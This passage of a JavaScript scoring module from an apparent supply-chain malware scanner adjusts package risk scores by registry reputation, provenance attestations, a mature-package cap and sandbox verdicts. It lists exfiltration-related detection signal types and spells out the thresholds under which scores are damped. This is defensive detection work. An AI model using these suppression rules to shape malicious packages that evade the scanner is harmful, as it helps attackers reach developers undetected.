  const age = meta.age_days ?? meta.package_age_days;
  if (_hasNumeric(age) && age > 0) {
    if (age > 1825) factor -= 0.5;       // 5+ years
    else if (age > 730) factor -= 0.3;   // 2+ years
    else if (age > 365) factor -= 0.15;  // 1+ year
    else if (age < 7) factor += 0.3;     // freshly published
    else if (age < 30) factor += 0.2;
    signalsApplied++;
  }
  // Version count (AUC 0.81). Many published versions = mature project.
  // Skip when value is missing (null/undefined/0) — 0 is the "metadata absent"
  // sentinel in ml-training data and cannot be distinguished from "single
  // unpublished version" without additional context.
  const versions = meta.version_count;
  if (_hasNumeric(versions) && versions > 0) {
    if (versions > 200) factor -= 0.3;
    else if (versions > 50) factor -= 0.2;
    else if (versions > 20) factor -= 0.1;
    else if (versions === 1) factor += 0.2;
    else if (versions <= 2) factor += 0.15;
    signalsApplied++;
  }
  // Weekly downloads (AUC 0.80). Top-tier traffic = hard to weaponise silently.
  const downloads = meta.weekly_downloads;
  if (_hasNumeric(downloads) && downloads > 0) {
    if (downloads > 1000000) factor -= 0.4;
    else if (downloads > 100000) factor -= 0.2;
    else if (downloads > 50000) factor -= 0.1;
    else if (downloads < 10) factor += 0.15;
    else if (downloads < 100) factor += 0.1;
    signalsApplied++;
  }
  // Repository presence (AUC 0.75). Tri-state: true → known repo, false →
  // explicitly absent (suspicious), null/undefined → unknown (no signal).
  if (meta.has_repository === false) {
    factor += 0.15;
    signalsApplied++;
  } else if (meta.has_repository === true) {
    // Slight reassurance — mature established projects almost always have repo
    factor -= 0.05;
    signalsApplied++;
  }
  // Author package count (AUC 0.75). 1 package = fresh author.
  const authorPkgs = meta.author_package_count;
  if (_hasNumeric(authorPkgs) && authorPkgs > 0) {
    if (authorPkgs === 1) factor += 0.15;
    else if (authorPkgs > 50) factor -= 0.1;
    signalsApplied++;
  }
  // FPR plan Chantier 4 : advanced registry signals. These complement the
  // basic AUC-tuned signals above. The first three are *boosts* used as a
  // safety net for Chantier 5's mature stable cap : an account takeover on a
  // mature package would otherwise be hidden by a passive multiplier.
  //
  //   maintainer_change_recent  -> +0.20 (Shai-Hulud / Axios pattern in 2026)
  //   publish_cadence_anomaly   -> +0.10 (publish frequency suddenly off)
  //   stable_ownership_2y       -> -0.15 (suppression douce, only structural)
  if (meta.maintainer_change_recent === true) {
    factor += 0.20;
    signalsApplied++;
  }
  if (meta.publish_cadence_anomaly === true) {
    factor += 0.10;
    signalsApplied++;
  }
  if (meta.stable_ownership_2y === true) {
    factor -= 0.15;
    signalsApplied++;
  }
  // P3 (provenance) : Sigstore-backed publish provenance (npm --provenance / PyPI
  // PEP 740). Two ASYMMETRIC signals:
  //   - regressed (earlier versions attested, latest is not) → build divergence /
  //     takeover suspicion (Ultralytics shape) → upweight. Always applies.
  //   - present on the live latest version → mild downweight, BUT only when the
  //     package shows no malice signal. A valid attestation proves WHICH pipeline
  //     built the package, NOT that the code is safe: the TeamPCP / "Mini Shai-Hulud"
  //     campaign (May 2026, 84 malicious TanStack versions) shipped VALID SLSA L3
  //     Sigstore attestations by hijacking the legitimate release runner's OIDC
  //     identity. Granting a trust bonus to an attested-but-malicious package would
  //     actively help the attacker, so the bonus is suppressed whenever malice is
  //     present (allowProvenanceBonus=false, set by applyReputationFactor).
  if (meta.provenance_regressed === true) {
    factor += 0.20;
    signalsApplied++;
  } else if (meta.has_provenance === true && allowProvenanceBonus) {
    factor -= 0.10;
    signalsApplied++;
  }
  // If no signals applied (metadata fully absent), return neutral 1.0 rather
  // than the default-shaped factor — avoid spurious adjustments on rows where
  // the registry data is simply missing.
  if (signalsApplied === 0) return 1.0;
  return Math.max(REPUTATION_FACTOR_BOUNDS.min, Math.min(REPUTATION_FACTOR_BOUNDS.max, factor));
}

// Track R: "confirmed malice" predicate, kept identical to the MT-1 ceiling bypass
// (HIGH_CONFIDENCE_MALICE_TYPES / compound / staged-C2). These are the signals the
// pipeline already trusts as never-benign-regardless-of-context; reusing the exact
// same definition keeps the reputation floor symmetric with the cap and bounds the
// FP cost to zero (a benign popular package carries none of these).
function _hasConfirmedMalice(threats) {
  if (!Array.isArray(threats)) return false;
  const hasHC = threats.some(t => HIGH_CONFIDENCE_MALICE_TYPES.has(t.type));
  const hasCompound = threats.some(t => t.compound === true);
  const hasStagedC2 = threats.some(t => t.type === 'staged_payload') &&
    threats.some(t => t.type === 'suspicious_domain' && t.severity === 'HIGH');
  // Stealth-exec + obfuscation compound (asyncapi/specs Miasma ATO 2026-07-14): a
  // detached/silent background process (silent_stealth_process / detached_process) shipped
  // with obfuscator.io-mangled code (js_obfuscation_pattern). Quasi-never benign, BUT the
  // component types are individually NOT in HIGH_CONFIDENCE_MALICE_TYPES (they fire on
  // pm2 / mongodb / anti-piracy bundles) so only the COMBINATION is confirmed-malice.
  // Measured ΔFPR=0 on the 130K-scan production ledger (2 matches, both malicious). Shared
  // predicate with the monitor webhook + reputation bypass (classify.hasStealthObfuscationCompound).
  const hasStealthObf = hasStealthObfuscationCompound({ threats });
  return hasHC || hasCompound || hasStagedC2 || hasStealthObf;
}

// P3 (TeamPCP / Mini Shai-Hulud hardening): broader malice predicate used to
// SUPPRESS the provenance-presence trust bonus. A valid Sigstore/PEP-740 attestation
// only proves the build pipeline's identity, not code safety — a compromised pipeline
// emits valid attestations for malicious code. So any HIGH/CRITICAL signal (not just
// the confirmed-malice set) must veto the provenance bonus, denying the attacker a
// confidence boost. Broader than _hasConfirmedMalice on purpose: the bonus is a
// trust grant, so we withhold it on weaker suspicion too.
function _hasMaliceSignal(threats) {
  if (!Array.isArray(threats)) return false;
  if (_hasConfirmedMalice(threats)) return true;
  return threats.some(t => t.severity === 'HIGH' || t.severity === 'CRITICAL');
}

// P4 (pre-release reputation): known maintainer-controlled pre-release dist-tag names.
const _PRERELEASE_TAG_RE = /^(next|canary|nightly|rc|beta|alpha|dev|experimental|preview|snapshot|edge|insider|insiders)$/i;

// True when the scanned version is published on a NON-latest pre-release dist-tag
// (e.g. dist-tags = { latest: "3.19.1", next: "3.19.0-nightly-..." } and we scan the
// nightly). Maintainer-controlled, so an attacker cannot put a payload on `next`
// without the account — and Track R still floors confirmed malice regardless.
function _isPrereleaseChannelVersion(metadata) {
  const dt = metadata && metadata.dist_tags;
  const sv = metadata && metadata.scan_version;
  if (!dt || typeof dt !== 'object' || typeof sv !== 'string') return false;
  for (const [tag, ver] of Object.entries(dt)) {
    if (ver === sv && tag !== 'latest' && _PRERELEASE_TAG_RE.test(tag)) return true;
  }
  return false;
}

function applyReputationFactor(result, metadata) {
  if (!result || !result.summary || !metadata) return null;
  // FPR plan : the reputation factor describes "how trustworthy this package
  // looks TODAY in the registry". Applying it to a historical / pinned-old /
  // vendored version with the same name would import today's good reputation
  // onto a code snapshot that may have been compromised at the time.
  // When both version fields are present we require them to match. When the
  // scan version is unknown (CLI scanning a directory without version field),
  // we fail open : skip the factor entirely rather than apply a multiplier
  // we cannot situate in time.
  // P4 (pre-release reputation): a canary/nightly/rc of an established package is a NEW
  // (not historical) version on a maintainer-controlled pre-release dist-tag, so it should
  // inherit the package's reputation — but only PARTIALLY (it is not the verified latest).
  // Any OTHER non-latest version (historical / pinned-old / vendored) keeps the full skip.
  let _prereleaseAttenuation = 1.0;
  if (
    typeof metadata.latest_version === 'string' &&
    typeof metadata.scan_version === 'string' &&
    metadata.latest_version !== metadata.scan_version
  ) {
    if (_isPrereleaseChannelVersion(metadata)) {
      _prereleaseAttenuation = 0.85;
    } else {
      return null;
    }
  }
  if (
    typeof metadata.latest_version === 'string' &&
    typeof metadata.scan_version !== 'string'
  ) {
    return null;
  }
  // P3 hardening: a valid attestation must NOT earn a trust bonus on a package that
  // also shows malice (TeamPCP attested-malware scenario). Withhold it here, where
  // the threat list is available.
  let factor = _factorFromMetadata(metadata, {
    allowProvenanceBonus: !_hasMaliceSignal(result.threats)
  });
  // P4: blend the factor toward neutral (1.0) for pre-release channel versions — they
  // get most of the reputation suppression but not 100% (they are not the verified latest).
  if (_prereleaseAttenuation !== 1.0) {
    factor = 1.0 + (factor - 1.0) * _prereleaseAttenuation;
  }
  if (factor === 1.0) {
    result.summary.reputationFactor = 1.0;
    return null;
  }
  const oldScore = result.summary.riskScore;
  let newScore = Math.max(0, Math.min(MAX_RISK_SCORE, Math.round(oldScore * factor)));
  // Track R: malice-aware floor. Only raises the score when the reputation multiplier
  // would otherwise bury a confirmed-malice detection under the alert threshold; never
  // touches benign packages (no confirmed-malice signal) so FPR is unaffected.
  if (newScore < REPUTATION_MALICE_FLOOR && _hasConfirmedMalice(result.threats)) {
    newScore = REPUTATION_MALICE_FLOOR;
  }
  result.summary.riskScore = newScore;
  result.summary.reputationFactor = factor;
  const rs = newScore;
  result.summary.riskLevel = rs >= _riskThresholds.CRITICAL ? 'CRITICAL'
    : rs >= _riskThresholds.HIGH ? 'HIGH'
      : rs >= _riskThresholds.MEDIUM ? 'MEDIUM'
        : rs > 0 ? 'LOW' : 'SAFE';
  return { factor, oldScore, newScore };
}

// ============================================
// FPR plan Chantier 5 : MATURE STABLE PACKAGE CAP
// ============================================
//
// Caps the risk score at MEDIUM (25) when a package satisfies *all* of the
// following structural conditions, none of which are recoverable by simple
// rule heuristics :
//
//   - >= 5 years old
//   - >= 50 published versions
//   - >= 10 000 weekly downloads
//   - stable_ownership_2y (registry signal from Chantier 4)
//   - no HIGH_CONFIDENCE_MALICE_TYPES present
//   - no IOC match
//   - no delta-added threats (skipped while Chantier 3 ships - the cap still
//     applies because the caller has not provided the field, and we treat
//     that as "no positive evidence of fresh malicious additions")
//
// This is the single structural suppression introduced by the FPR plan and
// always sits BETWEEN applyContextualFPCaps (which it composes with) and
// applySingleFireCriticalFloor (which can override it on hard signals). The
// reputation factor downstream multiplies what's left.
//
// Disabled by default ; gated behind MUADDIB_MATURE_CAP=1 until measured
// against the full evaluation corpus.

const MATURE_CAP_SCORE = 25;
const MATURE_MIN_AGE_DAYS = 5 * 365;
const MATURE_MIN_VERSION_COUNT = 50;
const MATURE_MIN_WEEKLY_DOWNLOADS = 10000;

const MATURE_CAP_IOC_TYPES = new Set([
  'ioc_match',
  'ioc_string_match',
  'known_malicious_hash',
  'known_malicious_package',
  'pypi_malicious_package',
  'shai_hulud_marker',
  'dependency_ioc_match'
]);

function applyMatureStableCap(result, registryMeta) {
  if (!result || !result.summary || !Array.isArray(result.threats)) return null;
  if (!registryMeta) return null;

  const reasons = {};

  // FPR plan : the cap MUST only fire when scanning the package's current
  // latest version. Historical / pinned-old / vendored versions of mature
  // packages bypass the cap so we never mask a static fixture of a real
  // attack (eslint-scope 3.7.2, chalk 5.6.1, coa 2.0.3, rc, solana-web3js,
  // ledgerhq-connect-kit etc.). Both fields must be present and equal.
  if (
    typeof registryMeta.latest_version !== 'string' ||
    typeof registryMeta.scan_version !== 'string' ||
    registryMeta.latest_version !== registryMeta.scan_version
  ) {
    return null;
  }
  reasons.scan_version = registryMeta.scan_version;
  reasons.latest_version = registryMeta.latest_version;

  if (!_hasNumeric(registryMeta.age_days) || registryMeta.age_days < MATURE_MIN_AGE_DAYS) {
    return null;
  }
  reasons.age_days = registryMeta.age_days;

  if (!_hasNumeric(registryMeta.version_count) || registryMeta.version_count < MATURE_MIN_VERSION_COUNT) {
    return null;
  }
  reasons.version_count = registryMeta.version_count;

  if (!_hasNumeric(registryMeta.weekly_downloads) || registryMeta.weekly_downloads < MATURE_MIN_WEEKLY_DOWNLOADS) {
    return null;
  }
  reasons.weekly_downloads = registryMeta.weekly_downloads;

  if (registryMeta.stable_ownership_2y !== true) {
    return null;
  }
  reasons.stable_ownership_2y = true;

  // delta_added_threats is provided by Chantier 3 ; treat undefined as 0 to
  // ship Chantier 5 standalone. When C3 wires through a real number, the
  // condition `> 0` correctly disables the cap on suspicious deltas.
  const deltaAdded = registryMeta.delta_added_threats;
  if (typeof deltaAdded === 'number' && deltaAdded > 0) {
    return null;
  }
  reasons.delta_added_threats = deltaAdded == null ? 0 : deltaAdded;

  for (const t of result.threats) {
    if (HIGH_CONFIDENCE_MALICE_TYPES.has(t.type)) return null;
    if (MATURE_CAP_IOC_TYPES.has(t.type)) return null;
  }

  if (result.summary.riskScore <= MATURE_CAP_SCORE) {
    return null; // already at/below cap, nothing to do
  }

  const oldScore = result.summary.riskScore;
  result.summary.riskScore = MATURE_CAP_SCORE;
  result.summary.matureStableCap = true;
  result.summary.matureStableCapReasons = reasons;
  const rs = MATURE_CAP_SCORE;
  result.summary.riskLevel =
    rs >= _riskThresholds.CRITICAL ? 'CRITICAL'
      : rs >= _riskThresholds.HIGH ? 'HIGH'
        : rs >= _riskThresholds.MEDIUM ? 'MEDIUM'
          : rs > 0 ? 'LOW' : 'SAFE';
  return { applied: true, oldScore, newScore: MATURE_CAP_SCORE, reasons };
}

/**
 * Hybrid v3 Phase 1: apply CRITICAL floor when a deterministic single-fire
 * type is present at HIGH+ severity. Mutates result.summary.riskScore /
 * riskLevel in-place. Always raises score, never lowers — cannot regress TPR.
 * Returns the list of triggering types (empty if no floor applied).
 *
 * Called AFTER applyContextualFPCaps so the floor wins over any contextual
 * reduction (an IOC hash match remains CRITICAL even if the package matches
 * a benign FP cluster pattern like "minified bundle without install").
 */
function applySingleFireCriticalFloor(result) {
  if (!result || !result.summary || !Array.isArray(result.threats)) return [];
  const triggers = [];
  for (const t of result.threats) {
    if (!SINGLE_FIRE_CRITICAL_TYPES.has(t.type)) continue;
    // Uncorroborated string IOC (applyStringIocCorroboration): no floor.
    if (t.type === 'ioc_string_match' && t.iocUncorroborated) continue;
    const rank = _SEV_RANK[t.severity];
    const minRank = SINGLE_FIRE_TYPE_MIN_RANK[t.type] !== undefined
      ? SINGLE_FIRE_TYPE_MIN_RANK[t.type]
      : SINGLE_FIRE_MIN_SEVERITY_RANK;
    if (rank === undefined || rank < minRank) continue;
    triggers.push({ type: t.type, severity: t.severity, file: t.file });
  }
  if (triggers.length === 0) return [];
  if (result.summary.riskScore < SINGLE_FIRE_CRITICAL_FLOOR) {
    result.summary.riskScore = SINGLE_FIRE_CRITICAL_FLOOR;
    const rs = result.summary.riskScore;
    result.summary.riskLevel =
      rs >= _riskThresholds.CRITICAL ? 'CRITICAL'
        : rs >= _riskThresholds.HIGH ? 'HIGH'
          : rs >= _riskThresholds.MEDIUM ? 'MEDIUM'
            : rs > 0 ? 'LOW' : 'SAFE';
  }
  return triggers;
}

// ── Sandbox verdict scoring contract ──
// Applied AFTER the sandbox completes a run triggered by evaluateSandboxTrigger.
// The verdict adjusts the static riskScore based on dynamic confirmation.
// Static stays the primary detection layer; sandbox is a borderline tribunal.
const SANDBOX_VERDICT_CONFIRMED_FLOOR = 75;
const SANDBOX_VERDICT_CHAIN_FLOOR = 60;
const SANDBOX_VERDICT_CLEAN_DELTA = 8;

const _CRITICAL_PRELOAD_TYPES = new Set([
  'sandbox_network_after_sensitive_read',
  'sandbox_known_exfil_domain',
  'sandbox_timer_delay_critical',
  'canary_exfiltration'
]);

const _HIGH_COMPOUND_TYPES = new Set([
  'sandbox_preload_sensitive_read',
  'sandbox_exec_suspicious',
  'sandbox_network_outlier'
]);

/**
 * Classify a sandbox run into a verdict and apply the score contract.
 *
 * Verdicts:
 *   - MALICIOUS_CONFIRMED: >=1 critical preload signal (sensitive read then network,
 *     known exfil domain, critical timer delay, canary exfiltration). Floor score at 75.
 *   - MALICIOUS_CHAIN: >=2 high-severity compound signals in the same run.
 *     Floor score at 60.
 *   - CLEAN_HIGH_CONFIDENCE: install completed, no fingerprint detected, no
 *     sandbox findings beyond DNS resolutions/registry traffic. Apply -8 delta.
 *   - INCONCLUSIVE: gVisor unavailable, install crashed, or fingerprint
 *     detected. Score unchanged, warning attached.
 *
 * Mutates result.summary.riskScore, riskLevel, and adds result.summary.sandboxVerdict.
 *
 * @param {object} result - Scan result with summary.{riskScore, riskLevel, ...}.
 * @param {object} sandboxResult - Output of runSandbox(): {score, severity, findings, raw_report, suspicious, inconclusive}.
 * @returns {{verdict:string, oldScore:number, newScore:number, signals:string[]}|null}
 */
function applySandboxVerdict(result, sandboxResult) {
  if (!result || !result.summary || !sandboxResult) return null;

  const findings = Array.isArray(sandboxResult.findings) ? sandboxResult.findings : [];
  const oldScore = result.summary.riskScore || 0;

  // Inconclusive path: explicit flag, or score === -1 sentinel.
  if (sandboxResult.inconclusive === true || sandboxResult.score === -1) {
    result.summary.sandboxVerdict = {
      verdict: 'INCONCLUSIVE',
      oldScore,
      newScore: oldScore,
      signals: findings.filter(f => f && f.type).map(f => f.type)
    };
    return result.summary.sandboxVerdict;
  }

  const findingTypes = findings.filter(f => f && f.type).map(f => f.type);
  const criticalSignals = findingTypes.filter(t => _CRITICAL_PRELOAD_TYPES.has(t));
  const highSignals = findingTypes.filter(t => _HIGH_COMPOUND_TYPES.has(t));

  // MALICIOUS_CONFIRMED: any single critical preload signal is enough.
  if (criticalSignals.length >= 1) {
    const newScore = Math.max(oldScore, SANDBOX_VERDICT_CONFIRMED_FLOOR);
    result.summary.riskScore = newScore;
    _refreshRiskLevel(result);
    result.summary.sandboxVerdict = {
      verdict: 'MALICIOUS_CONFIRMED',
      oldScore,
      newScore,
      signals: criticalSignals
    };
    return result.summary.sandboxVerdict;
  }

  // MALICIOUS_CHAIN: 2+ high-severity compound signals from preload analyzer.
  if (highSignals.length >= 2) {
    const newScore = Math.max(oldScore, SANDBOX_VERDICT_CHAIN_FLOOR);
    result.summary.riskScore = newScore;
    _refreshRiskLevel(result);
    result.summary.sandboxVerdict = {
      verdict: 'MALICIOUS_CHAIN',
      oldScore,
      newScore,
      signals: highSignals
    };
    return result.summary.sandboxVerdict;
  }

  // CLEAN_HIGH_CONFIDENCE: install completed, sandbox score 0, no findings
  // beyond INFO (DNS resolutions). Anti-fingerprint must NOT have been
  // detected (fingerprint detection is treated as inconclusive above).
  const actionableFindings = findings.filter(f => f && f.severity && f.severity !== 'INFO');
  const installCompleted = sandboxResult.score === 0 && !sandboxResult.inconclusive;
  if (installCompleted && actionableFindings.length === 0) {
    const newScore = Math.max(0, oldScore - SANDBOX_VERDICT_CLEAN_DELTA);
    result.summary.riskScore = newScore;
    _refreshRiskLevel(result);
    result.summary.sandboxVerdict = {
      verdict: 'CLEAN_HIGH_CONFIDENCE',
      oldScore,
      newScore,
      signals: []
    };
    return result.summary.sandboxVerdict;
  }

  // Default: signals present but below thresholds — record verdict, no change.
  result.summary.sandboxVerdict = {
    verdict: 'INCONCLUSIVE',
    oldScore,
    newScore: oldScore,
    signals: findingTypes
  };
  return result.summary.sandboxVerdict;
}

function _refreshRiskLevel(result) {
  const rs = result.summary.riskScore;
  result.summary.riskLevel =
    rs >= _riskThresholds.CRITICAL ? 'CRITICAL'
      : rs >= _riskThresholds.HIGH ? 'HIGH'
        : rs >= _riskThresholds.MEDIUM ? 'MEDIUM'
          : rs > 0 ? 'LOW' : 'SAFE';
}

/**
 * Read-only summary of the malice signals that the score floors look at, for the monitor
 * scan ledger (calibration of the floors against the reputation factor and the severity
 * reductions; no score is changed here).
 *   sf:        single-fire floor types that qualify at their current severity
 *   sfReduced: single-fire floor types whose original severity qualified but that a
 *              reduction moved below the floor gate, with the reduction rule names
 *   confirmed: the confirmed-malice predicate of the reputation floor
 * Returns null when none of the three is present.
 */
function floorSignals(threats) {
  if (!Array.isArray(threats)) return null;
  const sf = new Set();
  const sfReduced = new Map();
  for (const t of threats) {
    if (!t || !SINGLE_FIRE_CRITICAL_TYPES.has(t.type)) continue;
    if (t.type === 'ioc_string_match' && t.iocUncorroborated) continue;
    const minRank = SINGLE_FIRE_TYPE_MIN_RANK[t.type] !== undefined
      ? SINGLE_FIRE_TYPE_MIN_RANK[t.type] : SINGLE_FIRE_MIN_SEVERITY_RANK;
    const rank = _SEV_RANK[t.severity];
    if (rank !== undefined && rank >= minRank) { sf.add(t.type); continue; }
    const origRank = _SEV_RANK[t.originalSeverity];
    if (origRank === undefined || origRank < minRank) continue;
    const rules = Array.isArray(t.reductions) ? t.reductions.map(r => r && r.rule).filter(Boolean) : [];
    const prev = sfReduced.get(t.type) || new Set();
    for (const r of rules) prev.add(r);
    sfReduced.set(t.type, prev);
  }
  const confirmed = _hasConfirmedMalice(threats);
  if (sf.size === 0 && sfReduced.size === 0 && !confirmed) return null;
  return {
    sf: [...sf].sort(),
    sfReduced: [...sfReduced].map(([type, rules]) => ({ type, rules: [...rules].sort() })).sort((a, b) => a.type.localeCompare(b.type)),
    confirmed
  };
}

// FPR plan Chantier 3 - delta-aware decay. Re-exported here so the pipeline
// can call it after applyFPReductions and before applyCompoundBoosts (matching
// the plan : compounds operate on freshly-introduced patterns, never on stable
// long-standing ones, so we suppress noise BEFORE compound boosts run).
const { applyDeltaMultiplier } = require('./scoring/delta-multiplier.js');

module.exports = {
  SEVERITY_WEIGHTS, RISK_THRESHOLDS, MAX_RISK_SCORE, CONFIDENCE_FACTORS, getFindingConfidence,
  SINGLE_FIRE_CRITICAL_TYPES, SINGLE_FIRE_CRITICAL_FLOOR, DECAY_ALPHA,
  REPUTATION_FACTOR_BOUNDS, REPUTATION_MALICE_FLOOR,
  MATURE_CAP_SCORE, MATURE_MIN_AGE_DAYS, MATURE_MIN_VERSION_COUNT, MATURE_MIN_WEEKLY_DOWNLOADS,
  SANDBOX_VERDICT_CONFIRMED_FLOOR, SANDBOX_VERDICT_CHAIN_FLOOR, SANDBOX_VERDICT_CLEAN_DELTA,
  applyMatureStableCap, applySandboxVerdict, applyDeltaMultiplier,
  isPackageLevelThreat, computeGroupScore, computeGroupScoreDecay,
  applyFPReductions, applyCompoundBoosts, calculateRiskScore,
  applyConfigOverrides, resetConfigOverrides, getSeverityWeights, getRiskThresholds,
  applyContextualFPCaps, applySingleFireCriticalFloor, applyReputationFactor,
  applyStringIocCorroboration, STRING_IOC_CORROBORATION_TYPES,
  floorSignals
};
